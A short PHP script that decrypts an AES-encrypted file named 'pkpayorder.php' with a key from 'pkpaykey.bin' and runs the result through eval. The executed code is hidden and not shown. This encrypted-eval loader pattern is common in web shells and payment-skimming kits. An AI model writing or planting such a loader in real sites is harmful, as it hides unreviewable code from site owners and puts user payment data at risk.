<?php
$keyFile = 'pkpaykey.bin';           
$encryptedFile = 'pkpayorder.php';   

header('Content-Type: application/json');

if (!file_exists($keyFile) || !file_exists($encryptedFile)) {
    echo json_encode(["status" => "error", "message" => "Missing file."]);
    exit;
}

$keyAndIv = file_get_contents($keyFile);
$key = substr($keyAndIv, 0, 32); 
$iv = substr($keyAndIv, 32, 16);   
$encryptedContent = file_get_contents($encryptedFile);
$encryptedContent = base64_decode($encryptedContent);

if ($encryptedContent === false) {
    echo json_encode(["status" => "error", "message" => "Base64 decode failed."]);
    exit;
}

$encryptedContent = substr($encryptedContent, 16);
$decrypted = openssl_decrypt($encryptedContent, 'aes-256-cbc', $key, OPENSSL_RAW_DATA, $iv);
if ($decrypted === false) {
    echo json_encode(["status" => "error", "message" => "Decryption failed. Invalid key or corrupted file."]);
    exit;
}
eval("?>$decrypted");
?>
